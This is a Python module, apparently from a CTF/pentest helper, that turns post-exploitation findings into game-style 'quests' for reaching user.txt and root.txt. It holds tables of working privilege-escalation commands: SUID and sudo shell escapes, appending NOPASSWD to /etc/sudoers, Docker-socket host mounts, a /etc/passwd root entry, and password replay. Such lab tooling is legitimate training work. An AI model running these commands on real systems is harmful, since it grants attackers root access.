"""
Quêtes après l'accès initial : chaque piste devient une mission à valider, façon RPG.

Le but : après avoir obtenu un shell, ne jamais laisser le joueur sans « prochaine action ».
Une ligne principale (pied dans la place → user.txt → élévation → root.txt) donne le cap, et des
quêtes secondaires, nées de la sonde PrivEsc et des identifiants trouvés, disent quoi tenter et
avec quelle commande — que le joueur valide toujours avant de l'envoyer dans le shell.

Les quêtes sont recalculées à chaque fois à partir de l'état : rien n'est dupliqué dans le
state.json, seules la sonde (`state.privesc`) et les cases cochées/masquées à la main y vivent.
"""

from __future__ import annotations

import re

from chocoscan.workspace import State

# ── Signaux lus dans le journal et les shells ────────────────────────────────

_USER_FLAG = re.compile(r"(?i)user\.txt|local\.txt")
_ROOT_FLAG = re.compile(r"(?i)root\.txt|proof\.txt|administrator")


def _flag_kind(entry) -> str:
    """« user » ou « root » pour une entrée de flag, d'après son libellé puis sa phase."""
    label = f"{entry.text} {entry.detail}"
    if _ROOT_FLAG.search(label):
        return "root"
    if _USER_FLAG.search(label):
        return "user"
    return "root" if entry.phase == "post" else "user"


def _signals(state: State, sessions: list[dict]) -> dict:
    journal = state.journal or []
    flags = [e for e in journal if e.kind == "flag"]
    flag_kinds = {_flag_kind(e) for e in flags}
    connected = [s for s in sessions if s.get("connected") or s.get("alive")]
    return {
        "shell": bool(connected) or any(e.kind in ("foothold", "privesc") for e in journal),
        "root_shell": any(e.kind == "privesc" for e in journal),
        "user_flag": "user" in flag_kinds or (bool(flags) and "root" not in flag_kinds),
        "root_flag": "root" in flag_kinds,
        "probed": bool((state.privesc or {}).get("ts")),
        "linux": not (state.privesc or {}).get("os", "linux").startswith("win"),
    }


# ── Ligne principale ─────────────────────────────────────────────────────────

def _main_line(sig: dict) -> list[dict]:
    tty = ("python3 -c 'import pty;pty.spawn(\"/bin/bash\")'" if sig["linux"]
           else "powershell -nop -ep bypass")
    steps = [
        ("foothold", "Prendre pied sur la machine", "Un shell est reçu et stable.",
         sig["shell"], "", ""),
        ("stabilize", "Stabiliser le shell (TTY)", "Un vrai TTY : flèches, Ctrl+C, tabulation.",
         sig["probed"] or sig["user_flag"] or sig["root_flag"], tty if sig["linux"] else "", ""),
        ("user", "Lire le flag utilisateur", "Trouver et lire user.txt.",
         sig["user_flag"], "cat $(find / -name user.txt 2>/dev/null | head -1)" if sig["linux"]
         else "type C:\\Users\\*\\Desktop\\user.txt", ""),
        ("privesc", "Élever les privilèges", "Passer à root (ou SYSTEM/Administrateur).",
         sig["root_shell"] or sig["root_flag"], "", ""),
        ("root", "Lire le flag root", "Lire root.txt (ou proof.txt).",
         sig["root_flag"], "cat /root/root.txt" if sig["linux"]
         else "type C:\\Users\\Administrator\\Desktop\\root.txt", ""),
    ]
    # Une étape reste « en cours » tant que la précédente n'est pas finie : le cap est clair.
    out, prev_done = [], True
    for cat, title, why, done, cmd, ref in steps:
        out.append({"id": f"main:{cat}", "line": "main", "cat": cat, "title": title, "why": why,
                    "status": "done" if done else "todo", "severity": "info",
                    "current": prev_done and not done, "command": cmd, "ref": ref, "auto": True})
        prev_done = prev_done and done
    return out


# ── Quêtes secondaires : d'une piste PrivEsc à une commande ───────────────────

# Exploitation par binaire, quand le même geste marche en SUID et en sudo.
GTFO_SUID = {
    "bash": "{p} -p", "sh": "{p} -p", "dash": "{p} -p",
    "find": "{p} . -exec /bin/sh -p \\; -quit", "env": "{p} /bin/sh -p",
    "vim": "{p} -c ':py3 import os; os.execl(\"/bin/sh\", \"sh\", \"-pc\", \"reset; exec sh -p\")'",
    "nmap": "echo 'os.execute(\"/bin/sh\")' > /tmp/x.nse && {p} --script=/tmp/x.nse",
    "python3": "{p} -c 'import os;os.setuid(0);os.system(\"/bin/sh\")'",
    "python": "{p} -c 'import os;os.setuid(0);os.system(\"/bin/sh\")'",
    "perl": "{p} -e 'exec \"/bin/sh\";'", "awk": "{p} 'BEGIN {{system(\"/bin/sh\")}}'",
    "less": "{p} /etc/profile  # puis !/bin/sh", "more": "{p} /etc/profile  # puis !/bin/sh",
    "cp": "{p} /bin/sh /tmp/sh && chmod +s /tmp/sh && /tmp/sh -p",
    "tar": "{p} -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh",
}
GTFO_SUDO = {
    "find": "sudo {p} . -exec /bin/sh \\; -quit", "env": "sudo {p} /bin/sh",
    "vim": "sudo {p} -c ':!/bin/sh'", "nmap": "sudo {p} --interactive  # puis !sh",
    "python3": "sudo {p} -c 'import os;os.system(\"/bin/sh\")'",
    "python": "sudo {p} -c 'import os;os.system(\"/bin/sh\")'",
    "perl": "sudo {p} -e 'exec \"/bin/sh\";'", "awk": "sudo {p} 'BEGIN {{system(\"/bin/sh\")}}'",
    "less": "sudo {p} /etc/profile  # puis !/bin/sh", "more": "sudo {p} /etc/profile  # puis !/bin/sh",
    "man": "sudo {p} man  # puis !/bin/sh", "bash": "sudo {p}", "sh": "sudo {p}",
    "tee": "echo 'ALL ALL=(ALL) NOPASSWD:ALL' | sudo {p} -a /etc/sudoers",
    "tar": "sudo {p} -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh",
}
_BIN_IN_TITLE = re.compile(r"\b([A-Za-z][\w.+-]*)\b")


def _finding_command(f: dict) -> str:
    """La commande concrète à tenter pour une piste du triage PrivEsc (sinon vide)."""
    kind, title = f.get("kind", ""), f.get("title", "")
    if kind == "group" and "docker" in title:
        return "docker run -v /:/mnt --rm -it alpine chroot /mnt sh"
    if kind in ("sudo", "suid"):
        table = GTFO_SUDO if kind == "sudo" else GTFO_SUID
        words = [w for w in _BIN_IN_TITLE.findall(title) if w.lower() in table]
        if words:
            bn = words[-1].lower()
            path = f.get("evidence", "").strip().split()[0] if kind == "suid" and f.get("evidence", "").startswith("/") else bn
            return table[bn].format(p=path)
        if kind == "sudo":
            return "sudo -l   # puis exploiter l'entrée (voir GTFOBins)"
    if kind == "capability" and "cap_setuid" in title:
        bn = (_BIN_IN_TITLE.findall(title) or [""])[0]
        return f"{bn} -c 'import os;os.setuid(0);os.system(\"/bin/sh\")'  # si Python"
    if kind == "socket":
        return "docker -H unix:///var/run/docker.sock run -v /:/mnt --rm -it alpine chroot /mnt sh"
    if kind == "file":
        return "openssl passwd -1 -salt x pass  # puis ajoute une ligne root dans /etc/passwd"
    return ""


# Détections propres aux quêtes, lues dans la sortie brute de la sonde.
_CONTAINER = re.compile(r"(?i)/\.dockerenv|docker|kubepods|containerd|lxc")
_INTERNAL = re.compile(r"(?m)(?:^|\s)(?:127\.0\.0\.1|::1|localhost):(\d{2,5})\b")
_CRON_ROOT = re.compile(r"(?m)^\s*(?:[\d*/,\- ]+)\s+root\s+(\S+)")


def _extra_quests(state: State) -> list[dict]:
    raw = (state.privesc or {}).get("raw", "")
    out = []
    if raw and _CONTAINER.search(raw) and "==CONTAINER==" in raw:
        seg = raw.split("==CONTAINER==", 1)[1].split("==", 1)[0]
        if _CONTAINER.search(seg):
            out.append({"id": "side:container", "line": "side", "cat": "pivot", "severity": "medium",
                        "title": "Tu es dans un conteneur", "status": "todo", "auto": False,
                        "why": "La vraie cible est souvent l'hôte (passerelle Docker, souvent 172.17.0.1).",
                        "command": "ip route | grep default", "ref": ""})
    ports = sorted({p for p in _INTERNAL.findall(raw) if p not in ("", "0")})[:6]
    for p in ports:
        if p in ("22", "80", "443"):
            continue
        out.append({"id": f"side:int:{p}", "line": "side", "cat": "pivot", "severity": "medium",
                    "title": f"Service interne sur le port {p}", "status": "todo", "auto": False,
                    "why": "Écoute seulement en local : accessible depuis la machine, pas de l'extérieur. Monte un tunnel.",
                    "command": f"curl -s http://127.0.0.1:{p}/ | head", "ref": ""})
    for m in _CRON_ROOT.finditer(raw.split("==CRON==", 1)[-1] if "==CRON==" in raw else ""):
        script = m.group(1)
        if script.startswith("/") and script not in ("/bin/sh", "/bin/bash"):
            out.append({"id": f"side:cron:{script}", "line": "side", "cat": "privesc", "severity": "medium",
                        "title": f"Tâche cron root : {script}", "status": "todo", "auto": False,
                        "why": "Si le script (ou son dossier) est modifiable, root l'exécute pour toi.",
                        "command": f"ls -la {script}", "ref": ""})
            break
    return out


def _side_quests(state: State) -> list[dict]:
    pv = state.privesc or {}
    out = []
    for f in pv.get("findings", []):
        out.append({"id": f"side:{f.get('kind', '')}:{f.get('title', '')}"[:120], "line": "side",
                    "cat": "privesc", "title": f.get("title", ""), "why": f.get("why", ""),
                    "status": "todo", "severity": f.get("severity", "medium"),
                    "command": _finding_command(f), "ref": f.get("ref", ""), "auto": False})
    out += _extra_quests(state)
    # Chaque mot de passe trouvé : le rejouer sur les comptes de la machine.
    seen = set()
    for c in state.creds:
        secret = (c.secret or "").strip()
        if not secret or c.kind != "mot de passe" or secret in seen:
            continue
        seen.add(secret)
        who = c.user or "un compte"
        out.append({"id": f"side:cred:{c.user}:{secret[:12]}", "line": "side", "cat": "creds",
                    "title": f"Rejouer le mot de passe de {who}", "status": "todo", "severity": "medium",
                    "why": "Les utilisateurs réutilisent leurs mots de passe : teste su et SSH sur chaque compte.",
                    "command": f"su {c.user or 'root'}   # ou: ssh {c.user or 'root'}@127.0.0.1", "ref": "",
                    "auto": False})
    return out


# ── Assemblage ───────────────────────────────────────────────────────────────

def build(state: State, sessions: list[dict] | None = None) -> dict:
    sig = _signals(state, sessions or [])
    done, hidden = set(state.quest_done or []), set(state.quest_hidden or [])
    quests = _main_line(sig)
    for q in _side_quests(state):
        if q["id"] in hidden:
            continue
        if q["id"] in done:
            q["status"] = "done"
        quests.append(q)
    sev = {"high": 0, "medium": 1, "low": 2, "info": 3}
    quests.sort(key=lambda q: (q["line"] != "main", q["status"] == "done", sev.get(q["severity"], 4)))
    main = [q for q in quests if q["line"] == "main"]
    done_main = sum(1 for q in main if q["status"] == "done")
    current = next((q["title"] for q in main if q.get("current")), "" if done_main == len(main) else main[0]["title"])
    return {"quests": quests, "main_done": done_main, "main_total": len(main),
            "current": "Fini : la machine est à toi." if done_main == len(main) else current,
            "probed": sig["probed"], "os": "windows" if not sig["linux"] else "linux"}


def toggle(state: State, quest_id: str, done: bool) -> None:
    """Coche ou décoche une quête secondaire à la main (les quêtes principales sont automatiques)."""
    if quest_id.startswith("main:"):
        raise ValueError("Une quête principale se valide toute seule")
    kept = [q for q in (state.quest_done or []) if q != quest_id]
    state.quest_done = [*kept, quest_id] if done else kept


def hide(state: State, quest_id: str) -> None:
    if quest_id.startswith("main:"):
        raise ValueError("Une quête principale ne se masque pas")
    if quest_id not in (state.quest_hidden or []):
        state.quest_hidden = [*(state.quest_hidden or []), quest_id]
    state.quest_done = [q for q in (state.quest_done or []) if q != quest_id]
